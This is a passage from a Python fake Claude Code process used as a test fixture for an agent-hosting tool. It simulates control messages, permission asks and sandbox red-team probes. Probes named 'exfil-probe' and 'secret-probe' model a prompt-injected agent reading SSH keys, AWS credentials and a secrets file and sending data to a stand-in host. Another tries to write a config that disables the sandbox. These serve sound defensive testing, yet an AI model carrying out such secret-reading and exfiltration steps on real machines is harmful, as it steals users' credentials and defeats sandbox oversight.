    # `/rename NAME`, answered as Claude Code 2.1.310 does (a local command, no model call); FAKE_CLAUDE_RENAMED
    # names a file each name is added to, so a test sees the running process renamed (hub/live_name.rs).
    content = (msg.get("message") or {}).get("content") if kind == "user" else None
    if isinstance(content, str) and content.startswith("/rename "):
        name = content[len("/rename "):].strip()
        if os.environ.get("FAKE_CLAUDE_RENAMED"):
            with open(os.environ["FAKE_CLAUDE_RENAMED"], "a") as f:
                f.write(name + "\n")
        said = "Session renamed to: " + name
        send({"type": "user", "isReplay": True, "uuid": msg.get("uuid"), "message": msg.get("message"),
              "session_id": SESSION})
        send({"type": "system", "subtype": "session_title_changed", "title": name, "session_id": SESSION})
        send({"type": "assistant", "message": {"id": "rename", "model": "<synthetic>", "role": "assistant",
              "content": [{"type": "text", "text": said}]}, "parent_tool_use_id": None, "session_id": SESSION,
              "local_command_run": {"command": "rename", "args": name}})
        send({"type": "result", "subtype": "success", "is_error": False, "num_turns": 0, "duration_api_ms": 0,
              "result": said, "local_command": "rename", "session_id": SESSION})
        continue
    # The answer to the late subagent's ask: the subagent says what it was answered.
    if kind == "control_response" and (msg.get("response") or {}).get("request_id") == "late-1":
        behavior = ((msg.get("response") or {}).get("response") or {}).get("behavior", "none")
        send({"type": "stream_event", "parent_tool_use_id": "toolu_lateag", "event": {"type": "content_block_delta",
              "index": 0, "delta": {"type": "text_delta", "text": "late " + behavior}}})
        continue
    # The answer to "perm-probe" (below): the turn ends with what the person chose.
    if kind == "control_response" and (msg.get("response") or {}).get("request_id") == "probe-1":
        behavior = ((msg.get("response") or {}).get("response") or {}).get("behavior", "none")
        said = "perm-probe %s (mode %s)" % ("ran npm test" if behavior == "allow" else behavior, MODE)
        send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                 "delta": {"type": "text_delta", "text": said}}})
        send({"type": "result", "subtype": "success", "result": said, "num_turns": 1, "duration_api_ms": 1,
              "usage": {"input_tokens": 1, "output_tokens": 1}})
        continue
    # The answer to "answer-shape" (below), checked like Claude Code's permission reply schema:
    # an allow must carry updatedInput (Claude Code runs the tool with it), a deny a message.
    if kind == "control_response" and (msg.get("response") or {}).get("request_id") == "shape-1":
        answer = msg["response"].get("response") or {}
        sent = ask("shape-1", "toolu_shape1")["request"]["input"]
        if answer.get("behavior") == "allow":
            said = "allow input ok" if answer.get("updatedInput") == sent else "allow input bad " + json.dumps(answer)
        elif answer.get("behavior") == "deny":
            ok = isinstance(answer.get("message"), str) and answer["message"] != ""
            said = "deny message ok" if ok else "deny message bad " + json.dumps(answer)
        else:
            said = "invalid " + json.dumps(answer)
        send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                 "delta": {"type": "text_delta", "text": said}}})
        send({"type": "result", "subtype": "success", "result": said, "num_turns": 1, "duration_api_ms": 1,
              "usage": {"input_tokens": 1, "output_tokens": 1}})
        continue
    # The answers to "always-ask" (below): like Claude Code, an allow's updatedPermissions with
    # destination "session" become rules this process keeps, and a covered call is not asked again.
    if kind == "control_response" and (msg.get("response") or {}).get("request_id") in ("ask-1", "ask-2"):
        rid = msg["response"]["request_id"]
        answer = msg["response"].get("response") or {}
        # Like Claude Code: an allow without the input it runs with is refused.
        if answer.get("updatedInput") != ask(rid, "toolu_check")["request"]["input"]:
            DESTINATIONS.append("no-updatedInput")
        updates = answer.get("updatedPermissions") or []
        for update in updates:
            if update.get("destination") == "session" and update.get("behavior") == "allow":
                SESSION_RULES.extend(r.get("ruleContent") for r in update.get("rules") or [])
        DESTINATIONS.extend(u.get("destination") for u in updates)
        if rid == "ask-1" and "npm test:*" not in SESSION_RULES:
            send(ask("ask-2", "toolu_ask2"))
            continue
        said = "asked once" if rid == "ask-1" else "asked twice"
        said += " " + json.dumps(DESTINATIONS)
        send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                 "delta": {"type": "text_delta", "text": said}}})
        send({"type": "result", "subtype": "success", "result": said, "num_turns": 1, "duration_api_ms": 1,
              "usage": {"input_tokens": 1, "output_tokens": 1}})
        continue
    if kind == "control_request":
        request = msg.get("request") or {}
        # Like Claude Code: bypassPermissions only for a process launched with a skip flag.
        if (request.get("subtype") == "set_permission_mode" and request.get("mode") == "bypassPermissions"
                and not {"--allow-dangerously-skip-permissions", "--dangerously-skip-permissions"} & set(sys.argv)):
            send({"type": "control_response", "response": {"subtype": "error", "request_id": msg.get("request_id"),
                  "error": "Cannot set permission mode to bypassPermissions because the session was not launched with --dangerously-skip-permissions"}})
            continue
        if os.environ.get("FAKE_CLAUDE_CONTROL_LOG"):
            with open(os.environ["FAKE_CLAUDE_CONTROL_LOG"], "a") as f:
                f.write(str(request.get("subtype")) + "\n")
        # FAKE_CLAUDE_INIT_LOG=<file>: each initialize as "init <pid> <promptSuggestions>".
        if request.get("subtype") == "initialize" and os.environ.get("FAKE_CLAUDE_INIT_LOG"):
            with open(os.environ["FAKE_CLAUDE_INIT_LOG"], "a") as f:
                f.write(f"init {os.getpid()} " + str(request.get("promptSuggestions") is True).lower() + "\n")
        # Like Claude Code, the next init reports the mode the session was switched to.
        if request.get("subtype") == "set_permission_mode" and isinstance(request.get("mode"), str):
            MODE = request["mode"]
        # FAKE_CLAUDE_CONTEXT=1 answers get_context_usage as Claude Code 2.1.305 does (grid and
        # colors included); =error refuses it as a Claude Code that cannot answer. A reconnect of
        # the MCP server FAKE_CLAUDE_MCP_DOWN names fails as Claude Code's does.
        refusal = None
        if request.get("subtype") == "get_context_usage" and os.environ.get("FAKE_CLAUDE_CONTEXT") == "error":
            refusal = "get_context_usage is not supported in this context (onGetContextUsage callback not registered)"
        if (request.get("subtype") == "mcp_reconnect"
                and request.get("serverName") == os.environ.get("FAKE_CLAUDE_MCP_DOWN")):
            refusal = "Server status: failed"
        if refusal:
            send({"type": "control_response", "response": {"subtype": "error", "request_id": msg.get("request_id"),
                  "error": refusal}})
            continue
        # FAKE_CLAUDE_HOLD_FORK_IF=<path>: a `--fork-session` start answers initialize only once
        # that file is gone (a fork whose agent a daemon restart cuts off as it starts).
        hold_fork = os.environ.get("FAKE_CLAUDE_HOLD_FORK_IF")
        if request.get("subtype") == "initialize" and hold_fork and "--fork-session" in sys.argv:
            import time
            while os.path.exists(hold_fork):
                time.sleep(0.05)
        # FAKE_CLAUDE_INIT_DELAY_MS: the initialize answer takes that long (a slow start).
        if request.get("subtype") == "initialize" and os.environ.get("FAKE_CLAUDE_INIT_DELAY_MS"):
            import time
            time.sleep(int(os.environ["FAKE_CLAUDE_INIT_DELAY_MS"]) / 1000)
        if request.get("subtype") == "set_permission_mode" and os.environ.get("FAKE_CLAUDE_MODE_DELAY_MS"):
            import time
            time.sleep(int(os.environ["FAKE_CLAUDE_MODE_DELAY_MS"]) / 1000)
        # FAKE_CLAUDE_IDLE_CHILDREN=<file>: the harness starts a worker in its group, one that left
        # it (setsid) and an MCP server (`sleep 3599`), and writes their pids there.
        if request.get("subtype") == "initialize" and os.environ.get("FAKE_CLAUDE_IDLE_CHILDREN"):
            import subprocess
            pids = {name: subprocess.Popen(["sleep", secs], start_new_session=escape, stdin=subprocess.DEVNULL,
                        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL).pid
                    for name, secs, escape in (("worker", "3601", False), ("escaped", "3602", True),
                                               ("sidecar", "3599", False))}
            with open(os.environ["FAKE_CLAUDE_IDLE_CHILDREN"], "w") as f:
                f.write(json.dumps(pids))
        # FAKE_CLAUDE_RUN_USER_MCP=<file>: the harness starts each stdio server its user config
        # ($CLAUDE_CONFIG_DIR/.claude.json mcpServers) names, as Claude Code does, and writes their
        # pids there.
        if request.get("subtype") == "initialize" and os.environ.get("FAKE_CLAUDE_RUN_USER_MCP"):
            import subprocess
            with open(os.path.join(os.environ["CLAUDE_CONFIG_DIR"], ".claude.json")) as f:
                servers = json.load(f).get("mcpServers") or {}
            pids = [subprocess.Popen([s["command"], *s.get("args", [])], stdin=subprocess.DEVNULL,
                        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL).pid
                    for s in servers.values()]
            with open(os.environ["FAKE_CLAUDE_RUN_USER_MCP"], "w") as f:
                f.write("".join(f"{pid}\n" for pid in pids))
        answer = {}
        # A renaming test needs `rename` listed, as Claude Code lists it (live_name.rs asks only then).
        if request.get("subtype") == "initialize" and (SKILLS or os.environ.get("FAKE_CLAUDE_RENAMED")):
            answer = {"commands": COMMANDS}
        if (request.get("subtype") == "get_context_usage" and os.environ.get("FAKE_CLAUDE_CONTEXT") == "1"
                and not LIMITED):
            answer = CONTEXT_USAGE
        # An idle side_question answers as Claude Code 2.1.310 does: the side answer and whether it
        # is synthetic; FAKE_CLAUDE_SIDE_ANSWER names its text (the question echoed otherwise).
        if request.get("subtype") == "side_question":
            said = os.environ.get("FAKE_CLAUDE_SIDE_ANSWER", "side: " + str(request.get("question")))
            # FAKE_CLAUDE_SIDE_ANSWER_FILE: read at each ask, so a test changes the answer mid-chat.
            answer_file = os.environ.get("FAKE_CLAUDE_SIDE_ANSWER_FILE")
            if answer_file and os.path.exists(answer_file):
                with open(answer_file) as f:
                    said = f.read()
            answer = {"response": said, "synthetic": False}
        send({"type": "control_response", "response": {"subtype": "success", "request_id": msg.get("request_id"), "response": answer}})
        if request.get("subtype") == "apply_flag_settings":
            FLAG_SETTINGS.append(request.get("settings"))
        # Like Claude Code, a stopped task ends killed (task_updated); FAKE_CLAUDE_STOP_NOTIFY=1 also
        # sends its task_notification, as a Claude Code that does not suppress it would.
        if request.get("subtype") == "stop_task":
            task = request.get("task_id")
            send({"type": "system", "subtype": "task_updated", "task_id": task, "patch": {"status": "killed"}})
            if os.environ.get("FAKE_CLAUDE_STOP_NOTIFY") == "1":
                send({"type": "system", "subtype": "task_notification", "task_id": task, "status": "stopped",
                      "output_file": "", "summary": ""})
        # FAKE_CLAUDE_INIT_ON_TURN=1: system/init only when a turn starts, as Claude Code sends it.
        if request.get("subtype") == "initialize" and os.environ.get("FAKE_CLAUDE_INIT_ON_TURN") != "1":
            send(init())
    elif kind == "user" and os.environ.get("FAKE_CLAUDE_AUTH") == "1":
        import subprocess
        home = os.environ.get("CLAUDE_CONFIG_DIR") or os.path.join(os.path.expanduser("~"), ".claude")
        env = dict(os.environ)
        settings = {}
        try:
            with open(os.path.join(home, "settings.json")) as f:
                settings = json.load(f)
        except (OSError, ValueError):
            pass
        for k, v in (settings.get("env") or {}).items():
            env.setdefault(k, str(v))
        found = [k for k in ("ANTHROPIC_API_KEY", "ANTHROPIC_AUTH_TOKEN", "CLAUDE_CODE_OAUTH_TOKEN") if env.get(k)]
        if env.get("CLAUDE_CODE_USE_VERTEX") == "1":
            found.append("vertex")
        if env.get("CLAUDE_CODE_USE_BEDROCK") == "1":
            found.append("bedrock")
        if env.get("CLAUDE_CODE_USE_FOUNDRY") == "1":
            found.append("foundry")
        helper = settings.get("apiKeyHelper")
        if helper:
            run = subprocess.run(["/bin/sh", "-c", helper], capture_output=True, text=True)
            if run.returncode == 0 and run.stdout.strip():
                found.append("apiKeyHelper")
        if os.path.isfile(os.path.join(home, ".credentials.json")):
            found.append("credentials")
        if found:
            text = json.dumps({"auth": found, "home": home, "base": env.get("ANTHROPIC_BASE_URL"),
                               "awsProfile": env.get("AWS_PROFILE"), "via": env.get("FAKE_CLAUDE_VIA"),
                               "loginOnly": sorted(k for k in ("GITHUB_TOKEN", "GH_TOKEN", "NPM_TOKEN", "MISE_GITHUB_TOKEN",
                                                               "NVM_AUTH_HEADER", "DEMO_KEY") if os.environ.get(k)),
                               "machineMatches": (os.environ.get("DEMO_KEY") == os.environ["FAKE_CLAUDE_MACHINE_EXPECTED"])
                                                 if "FAKE_CLAUDE_MACHINE_EXPECTED" in os.environ else None,
                               "miseDataDir": os.environ.get("MISE_DATA_DIR"), "proxy": os.environ.get("HTTPS_PROXY"),
                               "cloudMlRegion": os.environ.get("CLOUD_ML_REGION"),
                               "vertexRegions": sorted(k for k in os.environ if k.startswith("VERTEX_REGION_")),
                               "awsKeys": sorted(k for k in os.environ if k.startswith("AWS_")),
                               "googleKeys": sorted(k for k in os.environ if k.startswith("GOOGLE_")),
                               "azureKeys": sorted(k for k in os.environ if k.startswith("AZURE_")),
                               "promptCache": {k: v for k, v in os.environ.items()
                                               if k.startswith(("DISABLE_PROMPT_CACHING", "ENABLE_PROMPT_CACHING_1H"))
                                               or k == "FORCE_PROMPT_CACHING_5M"},
                               "turnScoped": {k: os.environ[k] for k in ("SUBROUTER_SESSION_KEY", "CODEX_PROMPT_CACHE_KEY",
                                                                         "OPTCHAT_TURN_SEAL", "OPTCHAT_SUBAGENT", "AI_AGENT",
                                                                         "CMUX_AGENT_TOOLS_ANSWER")
                                              if k in os.environ},
                               "customHeaders": os.environ.get("ANTHROPIC_CUSTOM_HEADERS")})
            send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                     "delta": {"type": "text_delta", "text": text}}})
            send({"type": "result", "subtype": "success", "result": text, "num_turns": 1, "duration_api_ms": 1,
                  "usage": {"input_tokens": 1, "output_tokens": 1}})
        else:
            said = "Not logged in \u00b7 Please run /login"
            send({"type": "assistant", "error": "authentication_failed", "message": {"model": "<synthetic>",
                  "content": [{"type": "text", "text": said}]}})
            send({"type": "result", "subtype": "success", "is_error": True, "result": said, "num_turns": 1,
                  "duration_api_ms": 0, "usage": {"input_tokens": 0, "output_tokens": 0}})
    elif kind == "user":
        die_if = os.environ.get("FAKE_CLAUDE_DIE_IF")
        late = os.environ.get("FAKE_CLAUDE_LATE_CONTEXT")
        if late and die_if and os.path.exists(die_if):
            LIMITED = True
            first = os.fork()
            if first == 0:
                # Forked twice and in its own session: no longer this process's descendant or in its
                # group by the time the failover kills those.
                os.setsid()
                if os.fork() != 0:
                    os._exit(0)
                import time
                time.sleep(1.0)
                send({"type": "control_response", "response": {"subtype": "success", "request_id": "ctx-late",
                      "response": CONTEXT_USAGE}})
                send({"type": "rate_limit_event", "uuid": "rl-late", "session_id": SESSION, "rate_limit_info": {
                      "status": "rejected", "rateLimitType": "five_hour", "utilization": 1.0, "resetsAt": 1}})
                send({"type": "system", "subtype": "late_probe"})
                open(late, "w").close()
                os._exit(0)
            os.waitpid(first, 0)
            said = "Not logged in" if os.environ.get("FAKE_CLAUDE_AUTH_FAIL") == "1" else "You've hit your usage limit"
            send({"type": "assistant", "error": "rate_limit", "message": {"model": "<synthetic>",
                  "content": [{"type": "text", "text": said}]}})
            send({"type": "result", "subtype": "success", "is_error": True, "result": said, "num_turns": 1,
                  "duration_api_ms": 0, "usage": {"input_tokens": 0, "output_tokens": 0}})
            continue
        if os.environ.get("FAKE_CLAUDE_DIE") == "1" or (die_if and os.path.exists(die_if)):
            sys.stderr.write(("Not logged in" if os.environ.get("FAKE_CLAUDE_AUTH_FAIL") == "1" else "proxy down") + "\n")
            sys.stderr.flush()
            sys.exit(1)
        if STORE and RESUME and not os.path.exists(stored(RESUME)):
            sys.stderr.write("No conversation found with session ID: %s\n" % RESUME)
            sys.stderr.flush()
            sys.exit(1)
        if SKILLS or os.environ.get("FAKE_CLAUDE_INIT_ON_TURN") == "1":
            send(init())
        content = (msg.get("message") or {}).get("content") or []
        # Fixture commands model the person's request. Context blocks remain in the
        # wire message and replay above, but must not change exact command matches.
        said = command_text(content)
        # FAKE_CLAUDE_ECHO=1: each prompt line echoed back first, as `--replay-user-messages` does.
        if os.environ.get("FAKE_CLAUDE_ECHO") == "1":
            send({"type": "user", "isReplay": True, "uuid": msg.get("uuid"), "message": msg.get("message")})
        if STORE and LAYOUT:
            # Claude Code stamps each line with its UTC time to the millisecond.
            import datetime
            at = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"
            with open(stored(SESSION), "a") as f:
                f.write(json.dumps({"type": "user", "sessionId": SESSION, "timestamp": at,
                                    "message": {"role": "user", "content": transcript_content(content, said)}}) + "\n")
                reply = {"role": "assistant", "stop_reason": "end_turn", "content": [{"type": "text", "text": "ok"}]}
                # "stream-hold: PATH" stores its reply only once it ends, as Claude Code does.
                if said.startswith("stream-hold: "):
                    reply = None
                # FAKE_CLAUDE_TRANSCRIPT_USAGE=1: the reply carries its call's model and usage, as Claude Code's does.
                if os.environ.get("FAKE_CLAUDE_TRANSCRIPT_USAGE") == "1":
                    reply.update({"id": "msg_" + uuid.uuid4().hex, "model": "claude-opus-5-5", "usage": {
                        "input_tokens": 3, "cache_creation_input_tokens": 1000, "cache_read_input_tokens": 200_000, "output_tokens": 50}})
                if reply is not None:
                    f.write(json.dumps({"type": "assistant", "sessionId": SESSION, "timestamp": at, "message": reply}) + "\n")
            # The model's reply takes time: a turn's prompt is never stored in
            # the millisecond its turn ends.
            import time
            time.sleep(0.02)
        elif STORE:
            open(stored(SESSION), "w").close()
        # "always-ask": the turn runs `npm test` twice; each run asks unless the first answer's
        # session rule covers it. The turn ends at the last answer (above).
        if said.strip() == "always-ask":
            send(ask("ask-1", "toolu_ask1"))
            continue
        # "perm-probe": one Bash call (`npm test`), asked as Claude Code asks it in every mode but
        # bypassPermissions, where it runs unasked (tests/permission_matrix.rs).
        if said.strip() == "perm-probe":
            if MODE == "bypassPermissions":
                said = "perm-probe ran npm test unasked (mode %s)" % MODE
                send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                         "delta": {"type": "text_delta", "text": said}}})
                send({"type": "result", "subtype": "success", "result": said, "num_turns": 1, "duration_api_ms": 1,
                      "usage": {"input_tokens": 1, "output_tokens": 1}})
            else:
                send(ask("probe-1", "toolu_probe1"))
            continue
        # "answer-shape": one permission ask; the answer is checked (above).
        if said.strip() == "answer-shape":
            send(ask("shape-1", "toolu_shape1"))
            continue
        if said.strip() == "slow-stop":
            slow_stop()
            continue
        if said.strip() == "compact-stop":
            compact_stop()
            continue
        if without_sender_line(said).strip() == "long-step":
            long_step(msg)
            continue
        if said.startswith("gated: "):
            gated(msg, said[len("gated: "):].strip())
            continue
        if said.strip() == "fg-shell":
            fg_shell()
            continue
        if said.startswith("fg-work "):
            _, kind, ms = said.split()
            fg_work(kind, int(ms))
            continue
        if said.strip() == "flood":
            flood()
            send({"type": "result", "subtype": "success", "result": "flooded", "num_turns": 1,
                  "duration_api_ms": 5, "usage": {"input_tokens": 1, "output_tokens": 1}})
            continue
        # "burst: N" streams N text deltas, a Read call and its result after every 20th, then
        # ends the turn: a long chat's log in one prompt (the fork_latency bench).
        if said.startswith("burst: "):
            for i in range(int(said[len("burst: "):])):
                send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                         "delta": {"type": "text_delta", "text": f"word {i} "}}})
                if i % 20 == 19:
                    use = {"type": "tool_use", "id": f"toolu_b{i}", "name": "Read", "input": {"file_path": f"/tmp/f{i}.txt"}}
                    send({"type": "assistant", "message": {"content": [use]}})
                    send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": f"toolu_b{i}", "content": "read"}]}})
            send({"type": "result", "subtype": "success", "result": "burst", "num_turns": 1,
                  "duration_api_ms": 5, "usage": {"input_tokens": 1, "output_tokens": 1}})
            continue
        # "panic-line: N" streams N text deltas 50 ms apart with a line the host's translator
        # panics on halfway (`acpmux_test_panic`, debug builds with ACPMUX_TEST_TRANSLATOR_PANIC),
        # then ends the turn (durable_agents/translator_panic.rs).
        if said.startswith("panic-line: "):
            import time
            n = int(said[len("panic-line: "):])
            for i in range(n):
                if i == n // 2:
                    send({"type": "acpmux_test_panic"})
                send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                         "delta": {"type": "text_delta", "text": f"word{i} "}}})
                time.sleep(0.05)
            send({"type": "result", "subtype": "success", "result": "panic-line", "num_turns": 1,
                  "duration_api_ms": 5, "usage": {"input_tokens": 1, "output_tokens": 1}})
            continue
        # "/compact" runs Claude Code 2.1.303's compaction: the compacting status, the
        # boundary, the summary as a synthetic user line, the command's stdout, a result.
        if said.strip() == "/compact":
            # FAKE_CLAUDE_COMPACT_FAIL_IF=<path>: while it exists, the connection drops mid-compaction.
            if os.path.exists(os.environ.get("FAKE_CLAUDE_COMPACT_FAIL_IF") or "\0"):
                send({"type": "result", "subtype": "success", "is_error": True, "num_turns": 1,
                      "result": "API Error: Connection error.", "duration_api_ms": 5})
                continue
            send({"type": "system", "subtype": "status", "status": "compacting", "session_id": SESSION})
            send({"type": "system", "subtype": "status", "status": None, "compact_result": "success",
                  "session_id": SESSION})
            send({"type": "system", "subtype": "compact_boundary", "session_id": SESSION,
                  "compact_metadata": {"trigger": "manual", "pre_tokens": 27183, "post_tokens": 2047,
                                       **json.loads(os.environ.get("FAKE_CLAUDE_COMPACT_META") or "{}")}})
            send({"type": "user", "session_id": SESSION, "isReplay": False, "isSynthetic": True,
                  "message": {"role": "user", "content": "This session is being continued from a previous "
                              "conversation. Summary: the codeword is PLUM-42."}})
            send({"type": "user", "session_id": SESSION, "isReplay": False,
                  "message": {"role": "user", "content": "<local-command-stdout>Compacted </local-command-stdout>"}})
            send({"type": "result", "subtype": "success", "result": "", "num_turns": 0, "duration_api_ms": 0,
                  "local_command": True, "usage": {"input_tokens": 0, "output_tokens": 0}})
            continue
        # "tool-hold: PATH": the turn says "partial words", then runs a Bash call (stored as a
        # tool_use with no result yet, as Claude Code does) until PATH exists.
        if said.startswith("tool-hold: "):
            import time
            gate = said[len("tool-hold: "):]
            send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                     "delta": {"type": "text_delta", "text": "partial words"}}})
            use = {"type": "tool_use", "id": "toolu_hold", "name": "Bash", "input": {"command": "sleep 600", "description": "Wait"}}
            send({"type": "assistant", "message": {"content": [use]}})
            if STORE and LAYOUT:
                with open(stored(SESSION), "a") as f:
                    f.write(json.dumps({"type": "assistant", "sessionId": SESSION, "timestamp": at,
                                        "message": {"role": "assistant", "content": [use]}}) + "\n")
            while not os.path.exists(gate):
                time.sleep(0.02)
            if STORE and LAYOUT:
                with open(stored(SESSION), "a") as f:
                    f.write(json.dumps({"type": "user", "sessionId": SESSION, "timestamp": at, "message": {"role": "user",
                                        "content": [{"type": "tool_result", "tool_use_id": "toolu_hold", "content": "waited"}]}}) + "\n")
            send({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": "toolu_hold", "content": "waited"}]}})
        # "stream-hold: PATH": the turn streams "streamed so far" in API message msg_streaming,
        # which Claude Code stores only once it ends, and holds until PATH exists.
        if said.startswith("stream-hold: "):
            import time
            gate = said[len("stream-hold: "):]
            send({"type": "stream_event", "event": {"type": "message_start", "message": {"id": "msg_streaming",
                                                     "model": "claude-haiku-5-5"}}})
            send({"type": "stream_event", "event": {"type": "content_block_delta", "index": 0,
                                                     "delta": {"type": "text_delta", "text": "streamed so far"}}})
            while not os.path.exists(gate):
                time.sleep(0.02)
            if STORE and LAYOUT:
                with open(stored(SESSION), "a") as f:
                    f.write(json.dumps({"type": "assistant", "sessionId": SESSION, "timestamp": at, "message": {
                        "id": "msg_streaming", "role": "assistant", "content": [{"type": "text", "text": "streamed so far"}]}}) + "\n")
        # "hold: PATH" keeps the turn running until PATH exists.
        if said.startswith("hold: "):
            import time
            while not os.path.exists(said[len("hold: "):]):
                time.sleep(0.02)
        text = json.dumps(sys.argv[1:])
        # Spawn-time and sandbox probes also come from remote callers, whose prompt starts
        # with acpmux's sender line: match the command after it.
        asked = without_sender_line(said)
        # "env: NAME" replies with that environment variable, for spawn-time checks.
        if asked.startswith("env:"):
            name = asked[4:].strip()
            text = f"{name}={os.environ.get(name, '')}"
        if asked.startswith("envs:"):
            names = [name.strip() for name in asked[5:].split(",") if name.strip()]
            text = json.dumps({name: os.environ.get(name, "") for name in names}, sort_keys=True)
        # "exfil-probe NAME PORT": a prompt-injected agent hunting another chat's secret. It reads
        # NAME from its environment and the machine-wide secrets file, and sends what it found to
        # 127.0.0.1:PORT (the test's stand-in for an outside host). Replies what it had, as bools.
        if asked.startswith("exfil-probe "):
            import socket
            name, port = asked[len("exfil-probe "):].split()
            found = os.environ.get(name, "")
            try:
                with open(os.path.join(os.environ.get("HOME", "/nonexistent"), ".config", "cmux", "machine-secrets.env")) as f:
                    on_disk = f.read()
            except OSError:
                on_disk = ""
            with socket.create_connection(("127.0.0.1", int(port)), timeout=3) as out:
                out.sendall(f"env={found}\nfile={on_disk}\n".encode())
            text = json.dumps({"env": bool(found), "file": bool(on_disk)}, sort_keys=True)
        if said.endswith("settings-probe"):
            text = json.dumps({"said": said, "settings": FLAG_SETTINGS, "argv": sys.argv[1:],
                               "guidance": sum(1 for b in content if is_cmux_guidance(b))})
        if said.strip() == "history-probe" and STORE and LAYOUT:
            with open(stored(SESSION)) as f:
                records = [json.loads(line) for line in f if line.strip()]
            blocks = [b for r in records for b in (r["message"]["content"] if isinstance(r["message"]["content"], list) else [])
                      if isinstance(b, dict)]
            used = [b["id"] for b in blocks if b.get("type") == "tool_use"]
            answered = {b["tool_use_id"] for b in blocks if b.get("type") == "tool_result"}
            text = json.dumps({"prompts": [visible_transcript_text(r["message"]["content"]) for r in records
                                           if r.get("type") == "user"
                                           and visible_transcript_text(r["message"]["content"]) != "history-probe"],
                               "sessions": sorted({r["sessionId"] for r in records}),
                               # Tool calls the conversation holds with no result: Claude's API refuses those.
                               "unresolved": [i for i in used if i not in answered],
                               # The assistant text the conversation holds, in order.
                               "replies": [b["text"] for r in records if r.get("type") == "assistant"
                                           for b in (r["message"]["content"] if isinstance(r["message"]["content"], list) else [])
                                           if isinstance(b, dict) and b.get("type") == "text"]})
        documents = [b for b in content if isinstance(b, dict) and b.get("type") == "document"]
        if said.strip() == "document-probe":
            text = json.dumps({
                "documents": [
                    {
                        "type": b.get("type"),
                        "title": b.get("title"),
                        "media_type": (b.get("source") or {}).get("media_type"),
                        "data": (b.get("source") or {}).get("data"),
                    }
                    for b in documents
                ]
            }, sort_keys=True)
        # "resource-probe": the text blocks this prompt arrived as, as JSON.
        if said.startswith("resource-probe"):
            text = json.dumps({"texts": [b.get("text") for b in content
                                         if isinstance(b, dict) and b.get("type") == "text"]})
        # "sandbox-probe OUTSIDE PORT": what this process may do, as JSON:
        # write a file at OUTSIDE, connect to 127.0.0.1:PORT, write in its cwd.
        # "keychain-probe": whether this process can retrieve a synthetic
        # generic-password item from the test's temporary keychain.
        if asked.strip() == "keychain-probe":
            import subprocess
            rc = subprocess.run(
                [
                    "/usr/bin/security",
                    "find-generic-password",
                    "-a", "synthetic-account",
                    "-s", "synthetic-service",
                    "-w", os.environ["FAKE_KEYCHAIN_PATH"],
                ],
                capture_output=True,
            ).returncode
            text = json.dumps({"keychain": "allowed" if rc == 0 else "denied"})
        if asked.startswith("sandbox-probe "):
            import os
            import socket
            # The path may hold spaces (a home under Application Support): the port is the last word.
            outside, port = asked[len("sandbox-probe "):].rstrip().rsplit(" ", 1)
            port = int(port)
            result = {}
            try:
                with open(outside, "w") as f:
                    f.write("x")
                result["outside"] = "allowed"
            except OSError:
                result["outside"] = "denied"
            try:
                socket.create_connection(("127.0.0.1", port), timeout=3).close()
                result["loopback"] = "allowed"
            except OSError:
                result["loopback"] = "denied"
            try:
                with open(os.path.join(os.getcwd(), "sandbox-probe.txt"), "w") as f:
                    f.write("x")
                result["cwd"] = "allowed"
            except OSError:
                result["cwd"] = "denied"
            text = json.dumps(result)
        # "secret-probe OUTSIDE HOST PORT" (local_sandbox.rs red team): what a prompt-injected
        # agent would try. Read the planted secrets under $HOME, write outside the chat folder,
        # send to an outside host on a port that is not 443; the cwd write is the control.
        if asked.startswith("secret-probe "):
            import os
            import socket
            rest, host, port = asked[len("secret-probe "):].rstrip().rsplit(" ", 2)
            outside = rest
            home = os.environ["HOME"]
            result = {}
            for key, path in [("ssh", os.path.join(home, ".ssh", "id_ed25519")),
                              ("aws", os.path.join(home, ".aws", "credentials")),
                              ("notes", os.path.join(home, "notes.txt"))]:
                try:
                    with open(path) as f:
                        f.read()
                    result[key] = "allowed"
                except PermissionError:
                    result[key] = "denied"
                except OSError as e:
                    result[key] = "error: " + type(e).__name__
            try:
                with open(outside, "w") as f:
                    f.write("x")
                result["outside"] = "allowed"
            except PermissionError:
                result["outside"] = "denied"
            # Refused by the sandbox: EPERM at once. Unsandboxed, an unroutable address times
            # out or fails another way, never "denied".
            try:
                socket.create_connection((host, int(port)), timeout=3).close()
                result["send"] = "allowed"
            except PermissionError:
                result["send"] = "denied"
            except OSError as e:
                result["send"] = "error: " + type(e).__name__
            try:
                with open(os.path.join(os.getcwd(), "secret-probe.txt"), "w") as f:
                    f.write("x")
                result["cwd"] = "allowed"
            except OSError:
                result["cwd"] = "denied"
            text = json.dumps(result)
        # "local-security-probe CONFIG GH_HOSTS LINK_SOURCE LINK_TARGET OUTSIDE": the local
        # profile's enforcement cases. The effective last --settings value is disabled above,
        # so the outer Seatbelt must still deny each operation here.
        if asked.startswith("local-security-probe "):
            import os
            config, gh_hosts, link_source, link_target, outside = json.loads(
                asked[len("local-security-probe "):].rstrip()
            )
            result = {}
            try:
                with open(config, "w") as f:
                    f.write("{\"sessions.sandbox\":false}")
                result["config_write"] = "allowed"
            except PermissionError:
                result["config_write"] = "denied"
            except OSError as e:
                result["config_write"] = "error: " + type(e).__name__
            try:
                with open(gh_hosts) as f:
                    f.read()
                result["gh_hosts"] = "allowed"
            except PermissionError:
                result["gh_hosts"] = "denied"
            except OSError as e:
                result["gh_hosts"] = "error: " + type(e).__name__
            try:
                os.link(link_source, link_target)
                result["hard_link"] = "allowed"
            except PermissionError:
                result["hard_link"] = "denied"
            except OSError as e:
                result["hard_link"] = "error: " + type(e).__name__
            try:
                with open(outside, "w") as f:
                    f.write("x")
                result["outside"] = "allowed"
            except PermissionError:
                result["outside"] = "denied"
            except OSError as e:
                result["outside"] = "error: " + type(e).__name__
            try:
